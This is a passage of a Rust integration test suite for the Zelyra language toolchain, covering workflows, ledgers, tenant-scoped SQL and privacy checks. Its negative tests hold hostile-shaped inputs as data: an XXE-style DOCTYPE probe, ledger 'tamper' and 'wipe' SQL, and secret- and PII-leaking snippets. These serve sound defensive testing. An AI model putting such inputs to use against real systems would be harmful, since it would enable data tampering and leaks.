        transitions.iter().any(|t| {
            t["from"] == "submitted"
                && t["four_eyes_column"] == "created_by"
                && t["required_roles"] == serde_json::json!(["approver"])
                && t["guarded"] == true
        }),
        "{reflect_json}"
    );
    assert_eq!(reflect_json["workflows"][0]["name"], "PurchaseApproval");
    assert_eq!(reflect_json["workflows"][0]["timers"][0]["duration"], "72h");
    assert_eq!(
        reflect_json["workflows"][0]["timers"][0]["duration_seconds"],
        259_200
    );

    // 4. zelyra doc --workflows emits Mermaid with role, four-eyes, guarded, timer, and hooks
    let doc_res = run(&["doc", valid_file.to_str().unwrap(), "--workflows"]);
    assert!(
        doc_res.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&doc_res.stderr)
    );
    let doc_out = String::from_utf8_lossy(&doc_res.stdout);
    assert!(
        doc_out.contains("## PurchaseApproval (purchase_orders.status)"),
        "{doc_out}"
    );
    assert!(doc_out.contains("[role: approver]"), "{doc_out}");
    assert!(doc_out.contains("[four-eyes: created_by]"), "{doc_out}");
    assert!(
        doc_out.contains("[guarded] Amount must be positive."),
        "{doc_out}"
    );
    assert!(
        doc_out.contains("submitted --> escalate_order : [after 72h]"),
        "{doc_out}"
    );
    assert!(
        doc_out.contains("note right of approved : on enter"),
        "{doc_out}"
    );
    assert!(
        doc_out.contains("note right of rejected : compensate"),
        "{doc_out}"
    );

    // Negative 1: four_eyes referencing non-identity Decimal column fails schema check
    let bad_four_eyes = directory.join("bad_four_eyes.zyl");
    fs::write(
        &bad_four_eyes,
        r#"
table invoices {
    id: Id primary auto
    amount: Decimal(12, 2) required
    status: String(24) default "draft"
    states status {
        draft -> approved requires four_eyes(amount)
        approved -> final
    }
}
fn main() {}
"#,
    )
    .unwrap();
    let bad_fe_res = run(&["check", bad_four_eyes.to_str().unwrap()]);
    assert!(!bad_fe_res.status.success());
    assert!(
        String::from_utf8_lossy(&bad_fe_res.stderr).contains("requires an identity column"),
        "{}",
        String::from_utf8_lossy(&bad_fe_res.stderr)
    );

    // Negative 2: cyclic workflow timer is rejected by zelyra verify
    let cyclic_workflow = directory.join("cyclic.zyl");
    fs::write(
        &cyclic_workflow,
        r#"
table jobs {
    id: Id primary auto
    status: String(24) default "pending"
    states status {
        pending -> retrying
        retrying -> pending, done
        done -> final
    }
}

workflow RetryLoop on jobs.status {
    after 1h in pending -> retrying
    after 1h in retrying -> pending
}

fn main() {}
"#,
    )
    .unwrap();
    let cyclic_verify = run(&["verify", cyclic_workflow.to_str().unwrap(), "--json"]);
    assert!(!cyclic_verify.status.success());
    let cyclic_out = String::from_utf8_lossy(&cyclic_verify.stdout);
    assert!(
        cyclic_out.contains("timer cycle"),
        "stdout: {cyclic_out}\nstderr: {}",
        String::from_utf8_lossy(&cyclic_verify.stderr)
    );

    // Negative 3: workflow hook using undeclared capability fails capability check
    let bad_cap = directory.join("bad_cap.zyl");
    fs::write(
        &bad_cap,
        r#"
table tickets {
    id: Id primary auto
    status: String(24) default "open"
    states status {
        open -> closed
        closed -> final
    }
}

workflow TicketFlow on tickets.status {
    on enter closed {
        _ = read_text("README.md")
    }
}

fn main() {}
"#,
    )
    .unwrap();
    let bad_cap_res = run(&["check", bad_cap.to_str().unwrap()]);
    assert!(!bad_cap_res.status.success());
    assert!(
        String::from_utf8_lossy(&bad_cap_res.stderr).contains("FileSystem"),
        "{}",
        String::from_utf8_lossy(&bad_cap_res.stderr)
    );

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn financial_integrity_money_ledger_auditable_and_einvoice_work_and_fail_closed() {
    let directory = temporary_directory("zelyra-160-financial");
    fs::create_dir_all(&directory).unwrap();

    // 1. Positive suite: Money<C>, ledger, auditable, verify_ledger_balance, einvoice_xml + einvoice_validate
    let valid_file = directory.join("main.zyl");
    fs::write(
        &valid_file,
        r#"
ledger journal_entries {
    id: Id primary auto
    journal_id: Id required
    account: String(64) required
    debit: Decimal(12, 2) required
    credit: Decimal(12, 2) required
}

table contracts auditable {
    id: Id primary auto
    title: String(120) required
}

test "currency-safe Money arithmetic, conversion, ledger balance, and EN 16931 e-invoice" {
    a = money<EUR>("100.00")
    b = money<EUR>("19.00")
    gross_eur = a + b
    assert_eq(money_decimal<EUR>(gross_eur), decimal("119.00"))
    assert(gross_eur > a)

    usd = convert_money<EUR, USD>(money<EUR>("100.00"), decimal("1.10"))
    assert_eq(money_decimal<USD>(usd), decimal("110.00"))

    balanced = assert_ok(verify_ledger_balance([decimal("100.00"), decimal("19.00")], [decimal("119.00")]))
    assert_eq(balanced, decimal("119.00"))
    imbalance = assert_err(verify_ledger_balance([decimal("100.00")], [decimal("99.00")]))
    assert_eq(imbalance, "ledger imbalance: sum(debit) != sum(credit)")

    xml = assert_ok(einvoice_xml(
        "RE-2026-001",
        "2026-11-27",
        "EUR",
        "Muster & Partner GmbH",
        "Kunde <Nord> AG",
        decimal("100.00"),
        decimal("19.00"),
        decimal("119.00")
    ))
    assert(text_contains(xml, "urn:cen.eu:en16931:2017"))
    assert(text_contains(xml, "Muster &amp; Partner GmbH"))
    assert(text_contains(xml, "Kunde &lt;Nord&gt; AG"))
    assert_eq(assert_ok(einvoice_validate(xml)), true)

    bad_math = assert_err(einvoice_xml(
        "RE-2026-002",
        "2026-11-27",
        "EUR",
        "Seller",
        "Buyer",
        decimal("100.00"),
        decimal("19.00"),
        decimal("120.00")
    ))
    assert(text_contains(bad_math, "arithmetic mismatch"))

    xxe_err = assert_err(einvoice_validate("<!DOCTYPE foo><rsm:CrossIndustryInvoice/>"))
    assert(text_contains(xxe_err, "XXE"))
}

fn main() {}
"#,
    )
    .unwrap();

    let test_res = run(&["test", valid_file.to_str().unwrap()]);
    assert!(
        test_res.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&test_res.stdout),
        String::from_utf8_lossy(&test_res.stderr)
    );

    // Check bitemporal auditable columns in `zelyra db create`
    let ddl_res = run(&["db", "create", valid_file.to_str().unwrap()]);
    assert!(ddl_res.status.success());
    let ddl = String::from_utf8_lossy(&ddl_res.stdout);
    assert!(ddl.contains("valid_from"), "{ddl}");
    assert!(ddl.contains("valid_to"), "{ddl}");
    assert!(ddl.contains("recorded_at"), "{ddl}");
    assert!(ddl.contains("recorded_by"), "{ddl}");

    // Check `zelyra reflect --format=json` exports is_ledger & is_auditable
    let reflect_res = run(&["reflect", valid_file.to_str().unwrap(), "--format=json"]);
    assert!(reflect_res.status.success());
    let reflect_json: serde_json::Value = serde_json::from_slice(&reflect_res.stdout).unwrap();
    let tables = reflect_json["tables"].as_array().unwrap();
    assert!(
        tables
            .iter()
            .any(|t| t["name"] == "journal_entries" && t["is_ledger"] == true),
        "{reflect_json}"
    );
    assert!(
        tables
            .iter()
            .any(|t| t["name"] == "contracts" && t["is_auditable"] == true),
        "{reflect_json}"
    );

    // Negative 1: Mixing Money<EUR> + Money<USD> fails at compile time
    let mixed_currency = directory.join("mixed_currency.zyl");
    fs::write(
        &mixed_currency,
        r#"
fn main() {
    a = money<EUR>("10.00")
    b = money<USD>("10.00")
    _ = a + b
}
"#,
    )
    .unwrap();
    let mixed_res = run(&["check", mixed_currency.to_str().unwrap()]);
    assert!(!mixed_res.status.success());
    assert!(
        String::from_utf8_lossy(&mixed_res.stderr).contains("cannot mix currencies"),
        "{}",
        String::from_utf8_lossy(&mixed_res.stderr)
    );

    // Negative 2: UPDATE on ledger fails at compile time with E-LEDGER-001
    let ledger_update = directory.join("ledger_update.zyl");
    fs::write(
        &ledger_update,
        r#"
ledger journal_entries {
    id: Id primary auto
    debit: Decimal(12, 2) required
    credit: Decimal(12, 2) required
}

fn tamper(entry_id: Id) uses Database(write) {
    sql { UPDATE journal_entries SET debit = 0 WHERE id = :entry_id }
}

fn main() {}
"#,
    )
    .unwrap();
    let update_res = run(&["check", ledger_update.to_str().unwrap()]);
    assert!(!update_res.status.success());
    assert!(
        String::from_utf8_lossy(&update_res.stderr).contains("E-LEDGER-001"),
        "{}",
        String::from_utf8_lossy(&update_res.stderr)
    );

    // Negative 3: DELETE on ledger fails at compile time with E-LEDGER-001
    let ledger_delete = directory.join("ledger_delete.zyl");
    fs::write(
        &ledger_delete,
        r#"
ledger journal_entries {
    id: Id primary auto
    debit: Decimal(12, 2) required
    credit: Decimal(12, 2) required
}

fn wipe(entry_id: Id) uses Database(write) {
    sql { DELETE FROM journal_entries WHERE id = :entry_id }
}

fn main() {}
"#,
    )
    .unwrap();
    let delete_res = run(&["check", ledger_delete.to_str().unwrap()]);
    assert!(!delete_res.status.success());
    assert!(
        String::from_utf8_lossy(&delete_res.stderr).contains("E-LEDGER-001"),
        "{}",
        String::from_utf8_lossy(&delete_res.stderr)
    );

    // Backward compatibility: user-defined `fn money() -> Money` shadows `money<C>(...)`
    let shadow_money = directory.join("shadow_money.zyl");
    fs::write(
        &shadow_money,
        r#"
fn money() -> Money {
    return json_decode<Money>("\"19.99\"")
}

fn main() {
    print(money())
}
"#,
    )
    .unwrap();
    let shadow_res = run(&["run", shadow_money.to_str().unwrap()]);
    assert!(
        shadow_res.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&shadow_res.stdout),
        String::from_utf8_lossy(&shadow_res.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&shadow_res.stdout).trim(), "19.99");

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn redact_builtin_preserves_existing_function_names_across_backends() {
    let directory = temporary_directory("zelyra-redact-backends");
    fs::create_dir_all(&directory).unwrap();
    for (name, source, expected) in [
        (
            "builtin",
            "fn main() { print(redact(\"sample\")) }\n",
            "[REDACTED]",
        ),
        (
            "user_function",
            "fn redact(value: Int) -> Int { return value + 1 }\nfn main() { print(redact(41)) }\n",
            "42",
        ),
    ] {
        let entry = directory.join(format!("{name}.zyl"));
        fs::write(&entry, source).unwrap();
        for backend in ["ast", "mir", "bytecode"] {
            let output = run(&["run", entry.to_str().unwrap(), "--backend", backend]);
            assert!(
                output.status.success(),
                "{name} on {backend}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
            assert_eq!(String::from_utf8_lossy(&output.stdout).trim(), expected);
        }
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn user_functions_and_function_values_shadow_builtin_names_on_all_backends() {
    let directory = temporary_directory("builtin-name-shadowing");
    fs::create_dir_all(&directory).unwrap();

    for name in ["map", "find", "reduce", "unwrap_or", "push_mut", "pop_mut"] {
        let entry = directory.join(format!("{name}.zyl"));
        fs::write(
            &entry,
            format!(
                "fn {name}(value: Int) -> Int {{ return value + 1 }}\nfn main() {{ print({name}(41)) }}\n"
            ),
        )
        .unwrap();
        for backend in ["ast", "mir", "bytecode"] {
            let output = run(&["run", entry.to_str().unwrap(), "--backend", backend]);
            assert!(
                output.status.success(),
                "{name} on {backend}: {}",
                String::from_utf8_lossy(&output.stderr)
            );
            assert_eq!(
                String::from_utf8_lossy(&output.stdout).trim(),
                "42",
                "{name} on {backend}"
            );
        }
    }

    let function_value = directory.join("function_value.zyl");
    fs::write(
        &function_value,
        "fn increment(value: Int) -> Int { return value + 1 }\nfn main() { map: Function<(Int) -> Int> = &increment print(map(41)) }\n",
    )
    .unwrap();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            function_value.to_str().unwrap(),
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "function value on {backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(String::from_utf8_lossy(&output.stdout).trim(), "42");
    }

    let ordinary_builtin = directory.join("ordinary_builtin.zyl");
    fs::write(
        &ordinary_builtin,
        "fn main() { values: Map<String, Int> = Map { \"one\": 1 } print(values(values)) }\n",
    )
    .unwrap();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            ordinary_builtin.to_str().unwrap(),
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "unshadowed values builtin on {backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            String::from_utf8_lossy(&output.stdout).trim(),
            "[1]",
            "unshadowed values builtin on {backend}"
        );
    }

    let invalid = directory.join("invalid_argument.zyl");
    fs::write(
        &invalid,
        "fn map(value: Int) -> Int { return value }\nfn main() { print(map(\"wrong\")) }\n",
    )
    .unwrap();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", invalid.to_str().unwrap(), "--backend", backend]);
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(!output.status.success(), "wrong typed call on {backend}");
        assert!(stderr.contains("E-TYPE-001"), "{backend}: {stderr}");
        assert!(
            stderr.contains("expected `Int`, found `String`"),
            "{backend}: {stderr}"
        );
    }

    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn scoped_sql_union_checks_each_branch_and_preserves_diagnostic_codes() {
    let directory = temporary_directory("tenant-union-check");
    fs::create_dir_all(&directory).unwrap();
    let entry = directory.join("main.zyl");
    let left = "SELECT id FROM customers WHERE tenant_id = :tid";
    for (query, expected) in [
        (format!("{left} UNION ALL SELECT id FROM visits WHERE tenant_id = :tid"), None),
        (format!("WITH items AS ({left} UNION SELECT id FROM visits WHERE tenant_id = :tid) SELECT id FROM items"), None),
        (format!("{left} UNION ALL SELECT id FROM visits"), Some("E-TENANT-003")),
        (format!("{left} UNION ALL SELECT id FROM visits WHERE tenant_id = :other"), Some("E-TENANT-003")),
        (format!("{left} UNION ALL SELECT missing FROM visits WHERE tenant_id = :tid"), Some("E-SQL-004")),
    ] {
        let source = format!(r#"
            type TenantId = Id
            table customers scoped by tenant_id: TenantId {{ id: Id primary auto tenant_id: TenantId required }}
            table visits scoped by tenant_id: TenantId {{ id: Id primary auto tenant_id: TenantId required }}
            fn rows(tid: TenantId, other: TenantId) -> Int[] uses Database(read: [customers, visits]) {{
                return sql_decode<Int[]>(sql<Int[]> {{ {query} }})
            }}
            fn main() {{}}
        "#);
        fs::write(&entry, source).unwrap();
        let result = run(&["check", entry.to_str().unwrap()]);
        let stderr = String::from_utf8_lossy(&result.stderr);
        match expected {
            None => assert!(result.status.success(), "{query}: {stderr}"),
            Some(code) => {
                assert!(!result.status.success(), "{query}");
                assert!(stderr.contains(code), "{query}: {stderr}");
            }
        }
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
#[ignore = "requires ZELYRA_TEST_DATABASE_URL pointing to a disposable MariaDB or PostgreSQL database"]
fn scoped_sql_reads_and_writes_preserve_tenant_boundaries_on_live_databases() {
    use zelyra_runtime::{execute_api_function_with_capabilities_and_policies, Value};

    let database_url = std::env::var("ZELYRA_TEST_DATABASE_URL")
        .expect("ignored integration test needs a disposable database URL");
    let engine = if zelyra_database::is_postgres_url(&database_url) {
        "postgres"
    } else {
        "mariadb"
    };
    let table = format!("tenant_sql_release_{}", std::process::id());
    let source = format!(
        r#"
database main {{ engine: {engine} }}

type TenantId = Id

table {table} scoped by tenant_id: TenantId {{
    id: Id primary auto
    tenant_id: TenantId required
    label: String(32) required
}}

fn seed(tid: TenantId, left: String, right: String) uses Database(write: [{table}]) {{
    sql {{ INSERT INTO {table} (tenant_id, label) VALUES (:tid, :left), (:tid, :right) }}
}}

fn count_matches(tid: TenantId, label: String, expected: Int) -> Int uses Database(read: [{table}]) {{
    return sql_decode<Int>(sql<Int> {{
        WITH entries AS (SELECT tenant_id, label FROM {table} WHERE tenant_id = :tid)
        SELECT COUNT(*) FROM entries WHERE label = :label GROUP BY tenant_id HAVING COUNT(*) = :expected
    }})
}}

fn count_union(tid: TenantId) -> Int uses Database(read: [{table}]) {{
    return sql_decode<Int>(sql<Int> {{
        WITH entries AS (
            SELECT id FROM {table} WHERE tenant_id = :tid
            UNION ALL
            SELECT id FROM {table} WHERE tenant_id = :tid
        )
        SELECT COUNT(*) FROM entries
    }})
}}

fn count_union_distinct(tid: TenantId) -> Int uses Database(read: [{table}]) {{
    return sql_decode<Int>(sql<Int> {{
        WITH entries AS (
            SELECT id FROM {table} WHERE tenant_id = :tid
            UNION
            SELECT id FROM {table} WHERE tenant_id = :tid
        )
        SELECT COUNT(*) FROM entries
    }})
}}

fn rename(tid: TenantId) uses Database(write: [{table}]) {{
    sql {{ UPDATE {table} SET label = 'renamed' WHERE tenant_id = :tid AND label = 'shared' }}
}}

fn remove(tid: TenantId) uses Database(write: [{table}]) {{
    sql {{ DELETE FROM {table} WHERE tenant_id = :tid AND label = 'renamed' }}
}}

fn count_all(tid: TenantId) -> Int uses Database(read: [{table}]) {{
    return sql_decode<Int>(sql<Int> {{ SELECT COUNT(*) FROM {table} WHERE tenant_id = :tid }})
}}

fn count_for_api(tid: TenantId) -> Int uses Database(read: [{table}]) {{
    return count_union(tid)
}}

fn main() uses Database(read: [{table}]), Database(write: [{table}]) {{
    first = json_decode<TenantId>("1")
    second = json_decode<TenantId>("2")
    seed(first, "shared", "first only")
    seed(second, "shared", "second only")
    assert_eq(count_union(first), 4)
    assert_eq(count_union(second), 4)
    assert_eq(count_union_distinct(first), 2)
    assert_eq(count_union_distinct(second), 2)
    assert_eq(count_matches(first, "shared", 1), 1)
    rename(first)
    assert_eq(count_matches(first, "renamed", 1), 1)
    assert_eq(count_matches(second, "shared", 1), 1)
    remove(first)
    assert_eq(count_all(first), 1)
    assert_eq(count_all(second), 2)
    assert_eq(count_matches(second, "shared", 1), 1)
}}
"#,
    );
    let directory = temporary_directory("zelyra-live-tenant-sql");
    fs::create_dir_all(&directory).unwrap();
    let entry = directory.join("main.zyl");
    fs::write(&entry, &source).unwrap();

    for arguments in [&["check"][..], &["db", "apply"], &["run"]] {
        let output = Command::new(binary())
            .args(arguments)
            .arg(&entry)
            .env("ZELYRA_DATABASE_MAIN_URL", &database_url)
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "{engine} {arguments:?}: {}",
            String::from_utf8_lossy(&output.stderr).replace(&database_url, "[database URL]")
        );
    }
    let program = zelyra_parser::parse(&zelyra_lexer::lex(&source).unwrap()).unwrap();
    let call_api = |query_tenant, session_tenant| {
        execute_api_function_with_capabilities_and_policies(
            &program,
            "count_for_api",
            vec![Value::Int(query_tenant)],
            Some(&database_url),
            None,
            None,
            session_tenant,
        )
    };
    assert_eq!(call_api(1, Some(1)).unwrap(), Value::Int(2));
    assert_eq!(call_api(2, Some(2)).unwrap(), Value::Int(4));
    for session in [None, Some(2)] {
        assert_eq!(
            call_api(1, session).unwrap_err().message,
            "tenant-scoped API SQL requires the verified session tenant"
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn privacy_plans_and_inventory_use_the_resolved_business_schema() {
    let entry = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../examples/privacy_mini_erp.zyl"
    );
    let output = |command| {
        let result = run(&["privacy", command, entry, "--format=json"]);
        assert!(
            result.status.success(),
            "{}",
            String::from_utf8_lossy(&result.stderr)
        );
        result.stdout
    };
    let map_output = output("map");
    assert_eq!(map_output, output("map"));
    let inventory: serde_json::Value = serde_json::from_slice(&map_output).unwrap();
    let columns = inventory["columns"].as_array().unwrap();
    assert_eq!(columns.len(), 4);
    assert!(columns
        .iter()
        .any(|column| column["column"] == "billing_contact"
            && column["foreign_keys"] == serde_json::json!(["invoices.customer_id:customers"])));

    let export: serde_json::Value = serde_json::from_slice(&output("export-plan")).unwrap();
    assert_eq!(export["steps"][0]["table"], "customers");
    assert_eq!(
        export["steps"][0]["exported_pii_columns"],
        serde_json::json!(["email"])
    );
    assert_eq!(
        export["steps"][0]["excluded_secret_columns"],
        serde_json::json!(["external_token"])
    );

    let erase: serde_json::Value = serde_json::from_slice(&output("erase-plan")).unwrap();
    assert_eq!(erase["execution_evidence"], "UNVERIFIED");
    assert_eq!(erase["steps"][0]["table"], "payments");
    assert_eq!(erase["steps"][0]["action"], "retain_immutable_ledger");
    assert_eq!(erase["steps"][1]["table"], "invoices");
    assert_eq!(
        erase["steps"][1]["action"],
        "review_references_before_erasure"
    );
    assert_eq!(
        erase["steps"][1]["dependent_tables"],
        serde_json::json!(["payments"])
    );
    assert_eq!(erase["steps"][2]["table"], "customers");

    let directory = temporary_directory("zelyra-privacy-cycle");
    fs::create_dir_all(&directory).unwrap();
    let entry = directory.join("cycle.zyl");
    fs::write(
        &entry,
        r#"
table nodes {
    id: Id primary auto
    parent: Node?
    label: String(128) required @pii
}
fn main() {}
"#,
    )
    .unwrap();
    for command in ["export-plan", "erase-plan"] {
        let result = run(&["privacy", command, entry.to_str().unwrap(), "--format=json"]);
        assert!(!result.status.success());
        assert!(String::from_utf8_lossy(&result.stderr).contains("E-PRIVACY-002"));
        let report: serde_json::Value = serde_json::from_slice(&result.stdout).unwrap();
        assert_eq!(report["evidence_class"], "UNVERIFIED");
        assert_eq!(report["blocking_tables"], serde_json::json!(["nodes"]));
        assert_eq!(report["steps"], serde_json::json!([]));
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn privacy_information_flow_scoped_capabilities_and_verified_auth_v1() {
    let directory = temporary_directory("zelyra-170-privacy-auth");
    fs::create_dir_all(&directory).unwrap();
    let run = |args: &[&str]| Command::new(binary()).args(args).output().unwrap();

    // 1. Positive suite: @pii/@secret/@redact, redact(), scoped capabilities, zelyra privacy, reflect, verify
    let valid_file = directory.join("valid.zyl");
    fs::write(
        &valid_file,
        r#"
database main { engine: mariadb }

type TenantId = Id

struct CustomerDto {
    id: Id
    email: String @pii @redact
}

table users {
    id: Id primary auto
    email: Email required unique @pii
    password_hash: String(255) required @secret
    active: Bool default true
}

table auth_sessions {
    id: Id primary auto
    user: User required
    token_hash: String(64) required unique @secret
    expires_at: Timestamp required
}

table tenant_memberships {
    id: Id primary auto
    user_id: Int required
    tenant_id: TenantId required
    active: Bool required
}

table customers scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
    email: String(255) required @pii @redact
    api_key: String(128) required @secret
    status: String(32) required default "active"
    created_by: Id required
    states status {
        active -> suspended requires role("admin")
        suspended -> approved requires four_eyes(created_by)
        approved -> final
    }
}

table customer_notes scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
    customer_id: Id required references customers
    note: String(200) required
}

auth AppAuth {
    table: users
    sessions: auth_sessions
    memberships: tenant_memberships
}

fn log_safe(dto: CustomerDto) {
    print(redact(dto.email))
}

fn list_customers(tid: TenantId) -> CustomerDto[] uses Database(read: [customers]) {
    rows = sql<customers[]> {
        WITH active AS (
            SELECT id, email FROM customers WHERE tenant_id = :tid AND status = 'active'
        )
        SELECT id, email FROM active
    }
    return [CustomerDto { id: rows[0].id, email: rows[0].email }]
}

fn update_status(tid: TenantId, cid: Id) -> Int uses Database(write: [customers]) {
    sql { UPDATE customers SET status = 'suspended' WHERE tenant_id = :tid AND id = :cid }
    return 1
}

fn sync_datev(payload: String) -> String uses Network(allow: ["api.datev.de"]), FileSystem(scope: "exports/") {
    assert_eq(redact(payload), "[REDACTED]")
    return "ok"
}

api GET "/api/customers" {
    requires auth
    handler list_customers
    input {
        tid: TenantId
    }
    output CustomerDto[]
}

api POST "/api/customers/status" {
    requires auth
    handler update_status
    input {
        tid: TenantId
        cid: Id
    }
    output Int
}

fn main() {
    assert_eq(redact("alice@example.com"), "[REDACTED]")
    print("privacy ok")
}
"#,
    )
    .unwrap();

    let check_res = run(&["check", valid_file.to_str().unwrap()]);
    assert!(
        check_res.status.success(),
        "stdout: {}\nstderr: {}",
        String::from_utf8_lossy(&check_res.stdout),
        String::from_utf8_lossy(&check_res.stderr)
    );

    let test_res = run(&["run", valid_file.to_str().unwrap()]);
    assert!(test_res.status.success());
    assert!(String::from_utf8_lossy(&test_res.stdout).contains("privacy ok"));

    // Sensitivity annotations are supported during schema generation for both engines.
    let postgres_file = directory.join("valid_postgres.zyl");
    fs::write(
        &postgres_file,
        fs::read_to_string(&valid_file).unwrap().replace(
            "database main { engine: mariadb }",
            "database main { engine: postgres }",
        ),
    )
    .unwrap();
    for schema_file in [&valid_file, &postgres_file] {
        let ddl = run(&["db", "create", schema_file.to_str().unwrap()]);
        assert!(
            ddl.status.success(),
            "{}: {}",
            schema_file.display(),
            String::from_utf8_lossy(&ddl.stderr)
        );
        assert!(String::from_utf8_lossy(&ddl.stdout).contains("CREATE TABLE"));
    }

    // Verify zelyra privacy map|export-plan|erase-plan
    let map_json_res = run(&[
        "privacy",
        "map",
        valid_file.to_str().unwrap(),
        "--format=json",
    ]);
    assert!(
        map_json_res.status.success(),
        "{}",
        String::from_utf8_lossy(&map_json_res.stderr)
    );
    let map_json: serde_json::Value = serde_json::from_slice(&map_json_res.stdout).unwrap();
    assert_eq!(map_json["evidence_class"], "PROVEN");
    assert_eq!(map_json["legal_compliance_evidence"], "ASSUMED");
    assert!(map_json["columns"]
        .as_array()
        .unwrap()
        .iter()
        .any(|c| c["table"] == "customers"
            && c["column"] == "email"
            && c["privacy"] == "pii"
            && c["redact"] == true));
    assert!(map_json["external_sinks"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["function"] == "sync_datev"
            && s["capability"] == "Network(allow: [api.datev.de])"));

    let export_res = run(&[
        "privacy",
        "export-plan",
        valid_file.to_str().unwrap(),
        "--format=json",
    ]);
    assert!(export_res.status.success());
    let export_json: serde_json::Value = serde_json::from_slice(&export_res.stdout).unwrap();
    assert_eq!(export_json["plan"], "gdpr_art_15_20_export");
    assert!(!export_json["steps"].as_array().unwrap().is_empty());

    let erase_res = run(&[
        "privacy",
        "erase-plan",
        valid_file.to_str().unwrap(),
        "--format=json",
    ]);
    assert!(erase_res.status.success());
    let erase_json: serde_json::Value = serde_json::from_slice(&erase_res.stdout).unwrap();
    assert_eq!(erase_json["plan"], "gdpr_art_17_erasure");
    assert!(!erase_json["steps"].as_array().unwrap().is_empty());

    // Verify zelyra verify --json emits evidence_class PROVEN for Privacy & Authorization v1
    let verify_res = run(&["verify", valid_file.to_str().unwrap(), "--json"]);
    assert!(
        verify_res.status.success(),
        "{}",
        String::from_utf8_lossy(&verify_res.stderr)
    );
    let verify_json: serde_json::Value = serde_json::from_slice(&verify_res.stdout).unwrap();
    let entries = verify_json.as_array().unwrap();
    assert!(entries.iter().any(|e| e["kind"] == "privacy"
        && e["status"] == "PROVEN"
        && e["evidence_class"] == "PROVEN"));
    assert!(entries.iter().any(|e| e["kind"] == "authorization"
        && e["status"] == "PROVEN"
        && e["evidence_class"] == "PROVEN"));

    // Verify zelyra reflect exports privacy/redact & authorization summary
    let reflect_res = run(&["reflect", valid_file.to_str().unwrap(), "--format=json"]);
    assert!(reflect_res.status.success());
    let reflect_json: serde_json::Value = serde_json::from_slice(&reflect_res.stdout).unwrap();
    assert_eq!(reflect_json["authorization"]["auth_configured"], true);
    assert_eq!(reflect_json["authorization"]["protected_apis"], 2);
    assert_eq!(reflect_json["authorization"]["four_eyes_transitions"], 1);

    // 2. Negative Information Flow Matrix: every leak fails with E-PRIVACY-001
    for (name, snippet) in [
        (
            "secret_in_print",
            r#"
table k { id: Id primary auto api_key: String(64) required @secret }
fn main() uses Database(read) {
    rows = sql<k[]> { SELECT id, api_key FROM k }
    print(rows[0].api_key)
}
"#,
        ),
        (
            "secret_in_redact",
            r#"
fn leak(tok: String @secret) -> String { return redact(tok) }
fn main() {}
"#,
        ),
        (
            "pii_in_print_via_concat",
            r#"
fn echo_helper(v: String) -> String { return "email=" + v }
fn dump(email: String @pii) {
    wrapped = echo_helper(email)
    print(wrapped)
}
fn main() {}
"#,
        ),
        (
            "pii_on_public_api",
            r#"
struct PublicOut { email: String @pii }
fn get_customers() -> PublicOut[] { return [] }
api GET "/public" { handler get_customers output PublicOut[] }
fn main() {}
"#,
        ),
        (
            "secret_in_err",
            r#"
fn fail(s: String @secret) -> Result<Int, String> {
    return Err("failed for " + s)
}
fn main() {}
"#,
        ),
        (
            "classified_http_body",
            r#"
fn submit(body: String @pii) uses Network(allow: ["example.test"]) {
    _ = http_request("POST", "https://example.test/", [], Some(body))
}
fn main() {}
"#,
        ),
        (
            "pii_on_public_page",
            r#"
table contacts { id: Id primary auto email: String(255) required @pii }
page "/contact" {
    load contact = sql<Contact> { SELECT id, email FROM contacts }
    html { <p>{contact.email}</p> }
}
fn main() {}
"#,
        ),
        (
            "secret_in_tableview",
            r#"
table settings { id: Id primary auto token: String(64) required @secret }
tableview SettingsView {
    source sql<Settings[]> { SELECT id, token FROM settings }
    columns { id token }
}
fn main() {}
"#,
        ),
        (
            "classified_record_copy",
            r#"
struct Contact { email: String }
fn log_copy(email: String @pii) {
    contact = Contact { email: "placeholder@example.test" }
    updated = record_with(contact, "email", email)
    print(updated.email)
}
fn main() {}
"#,
        ),
        (
            "unresolved_privacy_callable",
            r#"
fn format_email(email: String @pii) -> String {
    callback: Function<(String) -> String> = |value| value
    return callback(email)
}
fn main() {}
"#,
        ),
    ] {
        let neg = directory.join(format!("{name}.zyl"));
        fs::write(&neg, snippet).unwrap();
        let res = run(&["check", neg.to_str().unwrap()]);
        assert!(!res.status.success(), "{name} should fail E-PRIVACY-001");
        let stderr = String::from_utf8_lossy(&res.stderr);
        assert!(stderr.contains("E-PRIVACY-001"), "{name}: {stderr}");
    }

    // 3. Negative Scoped Capability tests (static + runtime)
    let out_of_scope_table = directory.join("bad_table_scope.zyl");
    fs::write(
        &out_of_scope_table,
        r#"
table a { id: Id primary auto }
table b { id: Id primary auto }
fn read_b() -> Int uses Database(read: [a]) {
    rows = sql<b[]> { SELECT id FROM b }
    return len(rows)
}
fn main() {}
"#,
    )
    .unwrap();
    let scope_res = run(&["check", out_of_scope_table.to_str().unwrap()]);
    assert!(!scope_res.status.success());
    assert!(String::from_utf8_lossy(&scope_res.stderr).contains("E-CAP-001"));

    let out_of_scope_host = directory.join("bad_host_scope.zyl");
    fs::write(
        &out_of_scope_host,
        r#"
fn call_evil() -> String uses Network(allow: ["api.datev.de"]) {
